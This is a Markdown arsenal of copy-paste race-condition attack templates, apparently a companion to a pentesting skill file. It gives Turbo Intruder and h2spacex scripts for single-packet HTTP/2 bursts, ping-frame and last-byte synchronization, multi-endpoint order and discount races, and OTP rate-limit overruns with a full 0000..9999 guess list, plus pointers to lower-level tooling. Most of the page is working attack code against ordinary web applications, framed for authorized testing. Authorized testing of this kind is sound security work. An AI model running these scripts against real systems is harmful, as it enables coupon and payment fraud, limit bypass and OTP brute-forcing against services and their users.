# Race Condition Template Arsenal — `godmode-race-condition`

Copy-paste Turbo Intruder and h2spacex templates for every synchronization primitive. **Authorized testing only.** Keep bursts small, target reversible state, confirm the **side effect** (not just two 200s), and clean up. `SKILL.md` carries the curated subset and methodology.

> Load the exact request into Turbo Intruder (right-click → *Extensions → Turbo Intruder → Send to Turbo Intruder*), fix any session/CSRF token so every queued request is valid, then paste a template below.

---

## 1. Single-packet attack (HTTP/2) — the default

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)        # HTTP/2 single-packet
    for i in range(30):
        engine.queue(target.req, gate='race1')          # last frame of each stream withheld
    engine.openGate('race1')                            # release all at once -> ~1 ms spread

def handleResponse(req, interesting):
    table.add(req)                                       # inspect status/length/body for over-limit success
```

Success criterion: 2+ success responses where only one should occur, a negative balance, or a duplicate "unique" row.

---

## 2. Ping-frame refinement (2024, Kettle) — servers that process early

Kettle ("Listen to the whispers", 2024-08-07): add a sacrificial HTTP/2 PING frame so the OS coalesces the following header frames; sequence = PING, headers (final data withheld), wait ~100 ms, PING, final data frames. This is built into Burp's single-packet attack, so `Engine.BURP2` needs no change. The template below adds connection warming (a throwaway request first) on top. Note: the paper's "30,000 µs → 200 µs" is a timing-attack differential, not a race-window size.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    # warm + prime: send a throwaway request first so TCP/TLS/HTTP2 state is hot
    engine.queue(target.req, gate='warm')
    engine.openGate('warm')
    for i in range(30):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

For true PING-frame control (delay then PING then release) use **h2spacex** (section 7), which exposes the frame scheduling Turbo Intruder abstracts away.

---

## 3. Connection warming (reduce first-request skew)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    # a couple of innocuous warm-up requests on the same connection
    for _ in range(3):
        engine.queue(target.req, gate='warm')
    engine.openGate('warm')
    for i in range(30):
        engine.queue(target.req, gate='attack')
    engine.openGate('attack')

def handleResponse(req, interesting):
    table.add(req)
```

Use when the first request in a burst is consistently slower (cold caches, lazy init) and skews the window.

---

## 4. Multi-endpoint race (two different requests, one window)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    confirmOrder  = '''POST /order/confirm HTTP/2\r\nHost: TARGET\r\n...\r\n\r\n'''
    applyDiscount = '''POST /order/discount HTTP/2\r\nHost: TARGET\r\n...\r\n\r\n'''
    engine.queue(confirmOrder,  gate='r')
    engine.queue(applyDiscount, gate='r')
    engine.openGate('r')      # both land in the same window -> interleave server-side

def handleResponse(req, interesting):
    table.add(req)
```

Classic outcomes: item added to a paid order after totalling (free item); discount applied to an already-confirmed order; add-funds while withdrawing.

---

## 5. OTP / rate-limit overrun (wordlist of guesses)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    # target.req contains %s where the OTP goes; wordlist = 0000..9999 (only if in scope)
    for guess in wordlists.clipboard:
        engine.queue(target.req, guess, gate='otp')
    engine.openGate('otp')    # all read the same low attempt-counter before any increment commits

def handleResponse(req, interesting):
    if '200' in req.status or 'success' in req.response:
        table.add(req)
```

Only against a small candidate set, and only where explicitly authorized. The window — not brute-force volume — is the point; keep the set minimal.

---

## 6. Last-byte synchronization (HTTP/1.1 fallback)

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           engine=Engine.THREADED,
                           pipeline=False)
    for i in range(30):
        engine.queue(target.req, gate='race1')   # all but final byte pre-sent
    engine.openGate('race1')                      # release final bytes together

def handleResponse(req, interesting):
    table.add(req)
```

Use when the target has no HTTP/2. More jitter than single-packet; re-run several times — success is probabilistic.

---

## 7. h2spacex (Python, low-level HTTP/2 frame control)

Follows the repo's `examples/improved-spa-method.py` (h2spacex 1.2.x). Method names are the library's own.

```python
# pip install h2spacex
from time import sleep
from h2spacex import H2OnTlsConnection

conn = H2OnTlsConnection(hostname='TARGET', port_number=443)
headers = "content-type: application/json\n"          # one "name: value" per line
stream_ids = conn.generate_stream_ids(number_of_streams=20)
head_bytes, last_bytes = b'', b''
for sid in stream_ids:
    hdr_frames, last_data_frame = conn.create_single_packet_http2_post_request_frames(
        method='POST', headers_string=headers, scheme='https', stream_id=sid,
        authority='TARGET', body='{"code":"TEST"}', path='/coupon/redeem')
    head_bytes += bytes(hdr_frames)          # headers + data minus the last byte
    last_bytes += bytes(last_data_frame)     # frames carrying each request's last byte

conn.setup_connection()
conn.send_ping_frame()            # improved method (Kettle 2024)
conn.send_frames(head_bytes)
sleep(0.1)
conn.send_ping_frame()
conn.send_frames(last_bytes)      # all requests complete together

conn.start_thread_response_parsing(_timeout=3)
while not conn.is_threaded_response_finished:
    sleep(1)
for sid, r in conn.threaded_frame_parser.headers_and_data_frames.items():
    print(sid, r["nano_seconds"], r["header"])   # per-stream response time in ns (timing attacks)
conn.close_connection()
```

GET requests: the h2spacex wiki documents a `Content-Length: 1` method and a POST with `x-override-method: GET`.

Use h2spacex when you need explicit PING-frame timing, HTTP/2-specific edge cases, or scripting outside Burp.

---

## 8. First-sequence-sync (beyond the single-packet cap)

For races needing thousands of parallel requests or requests too large for one packet, RyotaK/GMO Flatt's first-sequence-sync uses IP fragmentation + TCP sequence reordering to land ~10,000 requests in ~166 ms. It is TCP/IP-layer work, not a Turbo Intruder template — use the published PoC tooling from the GMO Flatt research and confirm the technique is in scope (it is noisier at the network layer).

---

## 9. HTTP/3 (QUIC) races — QuicDraw

Where the edge is HTTP/3-only (no HTTP/2 to downgrade to), last-byte sync has been adapted to QUIC in CyberArk's open-source QuicDraw. Confirm the protocol first and use the tool's current release; treat it as experimental and verify in a lab before a live engagement.

---

## Success-criteria checklist (every template)

```text
[ ] 2+ "success" where only one should occur   OR
[ ] a counter/balance that went negative / past its limit   OR
[ ] a duplicate "unique" value (same email/username/order)
[ ] confirmed the SIDE EFFECT persisted (not just two HTTP 200s / idempotent retry)
[ ] recorded: request, parallel count, sync method; cleaned up created state
```
